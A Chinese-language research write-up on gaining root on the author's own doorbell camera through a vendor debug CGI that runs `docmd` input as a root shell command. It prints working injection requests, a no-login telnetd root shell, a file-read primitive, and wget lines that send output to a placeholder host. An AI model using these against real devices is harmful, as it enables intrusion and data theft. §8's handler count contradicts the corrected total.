# 相機端 root 命令執行：`trans_cmd_string.cgi?cmd=4000&docmd=`（2026-09-25）

> **範圍宣告**：本文只針對**自有裝置**（使用者購買的 BMW1 門鈴，fw 48.101.170.15）。
> 不涉及原廠雲端服務的攻擊。目的是取得自有裝置的控制權。

狀態：**2026-09-25 實機驗證完成（uid 0）**。全程**沒有燒錄任何分割區**、沒有拆機、
沒有 AP 模式。只需要相機的 P2P 憑證——也就是 App 用的那組。

---

## 1. 結論

一行 CGI 就是 **root**：

```
trans_cmd_string.cgi?cmd=4000&command=1&docmd=<任意 shell 命令>&
```

命令由 `encoder`（rcS 以 root 啟動）用 `/bin/sh -c` 執行，**uid=0**。

實測（P2P 通道送出，回應 `result="ok"`）：

```
$ python3 research/firmware/live_probe.py cgi \
    "trans_cmd_string.cgi?cmd=4000&command=1&docmd=id>/tmp/okam_id&"
   | result= 0;
   | var cmd=4000;
   | var result="ok";
   | result=0;
   | var command=1;
   | var uid="<CAMERA_UID>";  var vuid="<CAMERA_UID>";

$ python3 research/firmware/live_probe.py download /tmp/okam_id okam_id.txt
   | stream magic on channel 6: bb 55 bb 55
   | download complete: 32 bytes
$ cat okam_id.txt
uid=0(vstarcam2017) gid=0(root)
```

**這是原廠自己留的除錯後門，不是記憶體漏洞。** 沒有溢位、沒有繞過、沒有競態：
CGI 分派表裡就有一條把使用者參數交給 shell 的命令。

> **機制精確版（2026-09-25 更正）**：回呼 `0x4bbd58` 呼叫的 `0x4cda80` **不是 libc
> `system()`**，而是 `vfork()`（PLT `0x8820e0`）→ `execlp("/bin/sh","sh","-c",cmd)`
> （PLT `0x882050`；字串 `/bin/sh`、`sh`、`-c` 在 `0x72299c–0x7229a8`，另有
> `"error vfork"` 於 `0x722990`）→ `waitpid`（`0x881d40`），失敗時印
> `"execlp error: %s"`。
> **行為與 uid 0 不變**（仍是 `/bin/sh -c`、阻塞、root），本文稍早寫「`system()`」
> 是簡化說法；同文件 §2.4 的敘述才是精確的。

第二個 primitive 順帶確認：`download.cgi?path=<任意絕對路徑>&offset=0&` 可讀取
**裝置上任何檔案**。讀 + 執行 = 完整控制。

> **2026-09-25 更正**：原文寫「專案先前已用它取回 `/addfs/lib/libjzdl.so`」，
> 但倉庫裡**沒有任何由此取回的產物**，而 `libjzdl.so` 其實在**解包後的 rootfs**
> （`research/firmware/rootfs_extract/usr/lib/libjzdl.so`，只有 46 KB，是
> `/addfs/lib/` 的 dangling 符號連結目標，見 §4.2 與 §6.5）。本輪**實際展示過的**
> 讀檔只有 `/tmp/okam_id`（32 bytes）。

### 1.1 互動式 root shell（同日完成）

用同一條後門把 telnetd 叫起來，得到**免登入的 root shell**：

```
docmd=telnetd${IFS}-l${IFS}/bin/sh${IFS}-p${IFS}2000
```

`${IFS}` 是必要的——**空白不會原樣送達**（見 §4.1）。實測連線：

```
$ nc <CAMERA_IP> 2000
~ # id; uname -a; cat /etc/passwd
uid=0(vstarcam2017) gid=0(root)
Linux Zeratul 3.10.14-Archon #2 PREEMPT Thu Aug 25 16:19:11 CST 2022 mips GNU/Linux
vstarcam2017:<DES_HASH>:0:0:Administrator:/:/bin/sh
~ # ps
  ...
  296 vstarcam  1432 S    telnetd -l /bin/sh -p 2000
  303 vstarcam  1440 S    /bin/sh
```

`telnetd -l /bin/sh` 把 login 程式換成 shell 本身，所以**沒有帳號、沒有密碼**。
不需要 crack `vstarcam2017` 的 DES 雜湊（**值已遮蔽為 `<DES_HASH>`**：它與密碼
等價，而本專案的紀律是憑證值不進原始碼與文件——即使這台裝置已經有免密碼的
root shell，也沒有理由把可離線破解的雜湊留在倉庫裡）。

**壽命限制**：門鈴是電池裝置，RAM 內容在它入睡／重開後消失，shell 也跟著消失。
要用的時候再送一次 `docmd` 即可（`tools/okam-root shell`）。

> 原始輸出（未經修飾的擷取）：`research/firmware/live/okam_root_proof_2026-09-25.txt`


---

## 2. 靜態證據（可重現）

### 2.1 CGI 分派表就在 `.data`

`encoder` 的 CGI 表位於檔案位移 `0x4b8da4`（落在 `.data`，section vaddr
`0x898070`/file `0x488070`）→ **vaddr `0x8c8da4`**，共 **75 條**，每條 44 bytes：

```
name[32]  處理器 u32  回應 ID u16  旗標 u16  序號 u32
```

| CGI | handler | 回應 ID |
| --- | --- | --- |
| `trans_cmd_string.cgi` | `0x004bc654` (`CgiGeneralTransor`) | `0x60d1` |
| `download.cgi` | `0x004ae88c` (`CgiFileDownLoad`) | `0x60a1` |
| `get_record_file.cgi` | `0x004a9160` | `0x6007` |
| `upgrade_firmware.cgi` | `0x004b6824` | `0x6030` |

（完整 75 條：`axt` 不需要——表是循序的，讀 .data 即可。**2026-09-25 更正**：
原本寫「共 78 條 / vaddr `0x8b8da4`」，兩者都錯——依 44-byte 步長解析到
index 74 `moto_step_correct.cgi`（`0x4b9a5c`）為止，index 75（`0x4b9ae0`）
不是 CGI 名稱；而 vaddr 也不是 `檔案位移 + 0x400000`（那條規則只在第一個
LOAD segment、位移 < `0x482230` 時成立，`.data` 要多加 `0x10000`）。
`docs/FIRMWARE_CODE_EXEC_RESEARCH.md` 的 75 條是對的。）

### 2.2 `CgiGeneralTransor` 的 `cmd` 分派

`0x4bc654` 先解析 `cmd`（5 bytes 緩衝、`atoi`），再用一連串 `beq` 分派。
把「分支常數 → 分支目標 → 該目標區塊傳給通用 helper 的回呼」串起來，得到完整表
（**15 個分支**；其中 14 個走通用 helper，`cmd=2105` 直接呼叫 `0x4bb954`）：

| `cmd` | callback | 功能 |
| --- | --- | --- |
| 2013 (0x7dd) | `0x4bc1d8` | PTZ 預設位 |
| 2017 (0x7e1) | `0x4b765c` | 時段計畫 |
| **2101 (0x835)** | **`0x4b82f4`** | **`CgiServerManage`：`telnetd` / `killall -9 telnetd`** |
| 2105 (0x839) | `0x4bc944` | **視訊格式**（直接呼叫 `0x4bb954`，不走通用 helper；2026-09-25 補上） |
| 2106 (0x83a) | `0x4b841c` | 電源／偵測 |
| 2108 (0x83c) | `0x4ba6b8` | 燈號／警報模式 |
| 2109 (0x83d) | `0x4ba920` | 燈／警報器 |
| 2123 (0x84b) | `0x4bae98` | — |
| 2125 (0x84d) | `0x4bbbe0` | LED 隱藏 |
| 2126 (0x84e) | `0x4bbdec` | 人形 AI |
| 2127 (0x84f) | `0x4bc060` | enable |
| 2130 (0x852) | `0x4bb700` | — |
| 2131 (0x853) | `0x4bb384` | 活躍時段 |
| 2201 (0x899) | `0x4bb558` | data |
| **4000 (0xfa0)** | **`0x4bbd58`** | **`docmd` → `0x4cda80`（`vfork`+`execlp` `/bin/sh -c`，非 libc `system()`）** |

`2106/2109/2126/2131` 與 App 實際送出的指令族一致（見 [CGI 總表](CGI_REFERENCE.md) §10），
所以這張表不是推測。

### 2.3 通用 helper `0x4bc210`

```c
int helper(char *out, int outlen, char *query, int byte, void (*cb)(...))
{
    int command = 0, param = 0;
    getIntParam(query, "command", &command);   /* 必須成功，否則不呼叫 */
    getIntParam(query, "param",   &param);
    if (ok && cb) ret = cb(out, outlen, query, command);
    ...
}
```

所以送出時 **`command=<整數>` 是必要的**（`param` 可省略）。

### 2.4 `docmd` 回呼 `0x4bbd58`：**整段函式就是這個後門**

```c
int cb_docmd(char *out, int outlen, char *query, int command)
{
    char cmd[0x80];
    memset(cmd, 0, 0x80);
    if (getCgiParam(query, "docmd", cmd, 0x80) == 0)   /* 0 = 成功 */
        run_shell(cmd);                                 /* ← 直接執行 */
    return 0;
}
```

`run_shell`（`0x4cda80`）是專案裡到處在用的同一支工具函式：

```c
pid = vfork();
if (pid == 0) { execlp("/bin/sh", "sh", "-c", cmd, NULL); perror("execlp error: %s\n", cmd); }
waitpid(pid, &status, 0);
```

要點：

* 參數名就叫 **`docmd`**（"do command"），緩衝 **128 bytes**（`0x80`）。
* 命令走 `sh -c`，因此管線、重導、`;`、`$()` 全部可用。
* `system()` 會**等待**命令結束 → 長時間執行的程式必須自己脫離（`&`、daemon）。

### 2.5 其他 13 個回呼沒有 shell

> （分派器共 **15 個分支**：上表 14 個走通用 helper 的回呼，加 `cmd=2105`
> 直接呼叫 `0x4bb954`。`2105` 已於 2026-09-25 補進上表；「共 78 條」與漏列
> `2105` 是同一次稽核發現的。）

把 43 個 `jal 0x4cda80`（shell helper）呼叫點沿呼叫圖往上追到 CGI handler，
只有兩條**可注入**的路徑會走到：`cmd=2101`（`telnetd`／`killall`，命令字串是常數）與
`cmd=4000`（`docmd`，命令字串是**使用者輸入**）。其餘都是內部固定命令
（`mkdir -p %s`、`ls %s/%s`、`rm -f %s`、`mkdosfs -I %s`、`ifconfig %s down`…），
其 `%s` 來源是裝置自己產生的路徑／介面名，不是 CGI 參數。

---

## 3. 為什麼這件事很嚴重

| 面向 | 內容 |
| --- | --- |
| 需要什麼 | 相機的 P2P 密碼。**而雲端 `/user/device/Lists` 會把 `info.password`（P2P 密碼）明文回給任何持有帳號 token 的人**（[SECURITY_ANALYSIS](SECURITY_ANALYSIS.md) §2） |
| 需要實體接觸 | 不需要。P2P 通道即可，從網際網路任何位置 |
| 需要燒錄 | 不需要。改動只存在 RAM（見 §5） |
| 權限 | **uid 0**（`encoder` 由 rcS 以 root 啟動） |
| 原廠立場 | 這是**刻意留下**的除錯介面，不是意外 |

也就是說，本專案先前評估「P2P CGI 已可用」時，能夠做到的還只是**相機允許的動作**；
`cmd=4000` 之後，界線消失了：**相機允許的任何事情都可以做，包括它不允許的**。

---

## 4. 使用方式

### 4.1 送出一條命令（P2P）

```bash
python3 research/firmware/live_probe.py cgi \
  "trans_cmd_string.cgi?cmd=4000&command=1&docmd=<命令>&"
# 或使用包好的工具：
tools/okam-root exec "<命令>"
```

**空白是陷阱**（2026-09-25 實測）：請求列以空白分段，`docmd` 值裡的**原始空白會把
命令截斷**，後半段（連同參數）靜靜消失，而 CGI 照樣回 `result="ok"`。

* 失敗：`docmd=telnetd -p 2000 -l /bin/sh` → 2000 沒有 listener。
* 成功：`docmd=telnetd${IFS}-l${IFS}/bin/sh${IFS}-p${IFS}2000` → 2000 起來了。

`${IFS}` 在 `sh -c` 內展開成預設分隔字元，`$`、`{`、`}` 都不是查詢字串的特殊字元，
所以原樣送達。`tools/okam-root` 會自動把空白換成 `${IFS}`。

其他限制：

* 避免 `&`（會被當成下一個參數）；`|`、`>`、`;`、`$()` 經實測可用。
* `docmd` 緩衝 **128 bytes**，超過會截斷。
* 這個 rootfs **沒有 `head`、沒有 `wget` 符號連結**；要用 `busybox wget`。
  已確認存在的連結：`logger`、`netstat`、`ps`、`tftp`、`telnetd`、`sh`、`tr`、`vi`…


### 4.2 讀回輸出

```bash
python3 research/firmware/live_probe.py download /tmp/<檔名> out.txt
```

* `download.cgi?path=<絕對路徑>` 可讀任何檔案（含 `/etc/passwd`、`/config/*`）。
* **讀回通道不穩定**：第一次（`/tmp/okam_id`）成功，之後連續多次
  「`result= 0;` 但通道上沒有 stream」。同一檔案、同一 session 流程、連續重試都一樣。
  這是**已知限制**，不是命令沒執行——命令的副作用仍然成立。
* 替代讀回通道見 §6。

### 4.3 開一個 root shell（已驗證）

原廠自己就有 telnet 開關（`cmd=2101`）：

```
trans_cmd_string.cgi?cmd=2101&command=1&     # telnetd（port 23，走 /bin/login）
trans_cmd_string.cgi?cmd=2101&command=2&     # killall -9 telnetd
```

實測 `cmd=2101&command=1` 之後 **23 埠立刻 OPEN**，證明 telnetd applet 正常。
要走免登入的 shell，用 `cmd=4000` 指定參數：

```
docmd=telnetd${IFS}-l${IFS}/bin/sh${IFS}-p${IFS}2000
```

之後從**與相機同網段的機器**連：

```
nc <CAMERA_IP> 2000        # → ~ # 提示字元，uid=0
```

`tools/okam-root shell` 會做這件事並印出連線提示。相機入睡後 shell 消失，重送即可。


---

## 5. 風險與回復

* **本次沒有寫入快閃**：沒有碰 `mtd1`/`mtd2`/`mtd3`/`mtd4`，也沒有走
  `auto_download_file.cgi` 的燒錄路徑。
* rootfs（mtd3）是核心的 **initramfs**：開機時解到 RAM，所以 `/`、`/etc`、`/tmp`
  的改動**重開機即消失**。`docmd` 的副作用天然不持久。
* 唯一可能殘留的是 `/config`（jffs2，mtd5）與 SD 卡；本輪只寫了 `/tmp`。
* 若真的要持久化（例如把 telnetd 寫進 rcS），那是
  [FIRMWARE_CODE_EXEC_RESEARCH](FIRMWARE_CODE_EXEC_RESEARCH.md) 的燒錄路徑，
  風險與閘門在該文 §4／§6，規則不變：**先有 UART 救援，再寫任何東西。**

---

## 6. 未解與後續

1. ~~`docmd` 的空白是否被截斷~~ **已解**：會。原始空白讓命令在該處被截斷而 CGI 仍回
   `result="ok"`；改用 `${IFS}` 後 `telnetd -l /bin/sh -p 2000` 立即生效（§4.1／§4.3）。
   尚未逐字反組譯請求列解析，因此**「哪些字元還會截斷」只用實測界定**
   （已知可用：`|`、`>`、`>>`、`;`、`$()`、`${}`、`/`、`:`、`-`）。
2. ~~telnetd 為何沒起來~~ **已解**：applet 正常，是命令被空白截斷。
   `cmd=2101&command=1`（原廠開關）與 `docmd=telnetd${IFS}…` 都會讓埠立刻 OPEN。
3. **`download.cgi` 讀回不穩定**：第一次一定成功、之後幾乎全失敗，原因未明
   （可能與相機的檔案傳送狀態機或 session 綁定有關；文件 §5b 曾記錄 channel／串流
   回呼與 session 表的關係）。有 shell 之後，這條路的價值下降——
   需要讀檔時直接走 shell 或反向通道即可。
4. **持久化**：目前 shell 隨相機入睡消失。要「開機即 telnetd」就得改 rootfs 並燒錄，
   也就是 [FIRMWARE_CODE_EXEC_RESEARCH](FIRMWARE_CODE_EXEC_RESEARCH.md) 的第 3 階段；
   在 UART 救援能力建立之前不應進行（該文 §4 的鐵則不變）。
5. **`/system` 與 `/addfs`**：`/system`（mtd4 squashfs，內含 `modules/param/version/www`）
   已可由 root 直接打包；**`/addfs` 在這台裝置上根本不存在**——rootfs 裡
   `libjzdl.so`、`libpersonDet_inf.so`、`libmxu_*` 那批符號連結全是 dangling，
   證實先前的推測：AI 推論庫不在這台機器上。
6. **SD 卡其實有掛載**：`/proc/mounts` 顯示 `/dev/mmcblk0p1 → /mnt/sda0 (vfat, rw)`，
   裝置節點 `/dev/mmcblk0`、`/dev/mmcblk0p1` 都在。所以 `get_status.cgi` 的
   `sdtotal=0`／`record_sd_status=0` 是**回報層**的問題，不是「卡沒插好」——
   這條線索可以直接接到專案裡「SD 讀不到」的未解問題。

### 6.1 反向通道（本次為驗證而建，用完要拆）

相機與 Kali 不同網段，但**相機與 Windows 主機同網段**（見 §7）。因此在 Windows 上
開一個暫時的 TCP listener，讓相機用 `busybox wget` 主動回連，就能把命令輸出帶出來：

```
docmd=busybox${IFS}wget${IFS}-qO-${IFS}http://<REVERSE_HOST_IP>:<PORT>/<標記>
docmd=id>/tmp/o;busybox${IFS}wget${IFS}-qO-${IFS}--post-data="$(cat${IFS}/tmp/o)"${IFS}http://<REVERSE_HOST_IP>:<PORT>/id
```

注意：**這個 rootfs 沒有 `/bin/wget` 符號連結**，一定要寫 `busybox wget`
（**2026-09-25 更正**：`telnetd` 的連結在 **`/sbin/telnetd`**，不是 `/bin`；
`/bin` 裡確定有 `logger`、`netstat`、`ps`、`tftp` 等 busybox 連結）。
本次最終沒有用到它——`telnetd` 的 shell 已足夠——所以**這條通道尚未實測**。

清理：刪除 Windows 防火牆規則 `okam-listener-4000`、停掉 listener、刪掉
`C:\Users\Public\okam_listener.ps1` 與其 log。**本次已於收尾時完成清理。**

---

## 7. 環境事實（本次量到，之後會用到）

| 事實 | 值 |
| --- | --- |
| 相機 station IP | `<CAMERA_IP>`（`get_params.cgi` 自報，與 ARP 一致） |
| Windows 主機（跑本專案的 WSL2 宿主） | `<WSL_HOST_IP>`，**與相機同網段** |
| WSL2 → 相機 | TCP 可達；回 **RST** 代表埠沒開，不是被防火牆丟包 |
| 相機 → 網際網路 | 可（雲端/P2P 都在用） |
| 相機睡眠行為 | 電池門鈴：喚醒後數十秒內可用，之後回到 sleep；連續 session 偶爾失敗 |

root shell 內量到的（`ps`、`/proc/mtd`、`/proc/mounts`、`ls`）：

| 項目 | 值 |
| --- | --- |
| 分割區 | `boot 256K / tag 640K / kernel 2560K / rootfs 4M / system 384K / param 256K / all 8M`（與 u-boot `mtdparts` 一致） |
| `/` | `rootfs rw`（initramfs，RAM） |
| `/system` | `/dev/mtdblock4` squashfs `ro`，內容 `modules param version www` |
| `/mnt/sda0` | `/dev/mmcblk0p1` vfat `rw` ← **SD 卡有掛載** |
| `/dev` | 有 `ptmx`、`mtdblock0-6`、`mmcblk0(p1)`、`logdev`、`watchdog`、`zram0/1` |
| 行程 | `system_call_daemon`、`vp_logread`、`encoder`（root）、`getty -L console 115200` |
| 核心 | `Linux 3.10.14-Archon #2 PREEMPT`（`uname -a`）、hostname `Zeratul` |
| 缺少的 applet 連結 | `head`、`wget`（要用 `busybox wget`） |


---

## 8. 方法（怎麼找到的）

1. 從 `.data` 的 CGI 分派表把 **78 個 handler** 全部列出（表是循序的）。
2. 反組譯 `CgiGeneralTransor`，把 `cmd` 的 `beq` 鏈與「區塊 → 回呼指標」對起來。
3. 掃出全檔 43 個 `jal 0x4cda80`（`vfork`+`execlp("/bin/sh","sh","-c")`）呼叫點，
   沿呼叫圖往上找哪個 CGI 到得了。
4. 兩個回呼到得了：`cmd=2101`（常數命令）與 `cmd=4000`（`docmd` 參數）。
5. 實機：送 `cmd=4000&docmd=id>/tmp/okam_id&`，用 `download.cgi` 讀回，得到 `uid=0`。

> 教訓：**「已可送 CGI」不等於「只能送 App 會送的 CGI」。**
> 分派表是裝置端的真相，App 的指令清單只是它的一個子集。
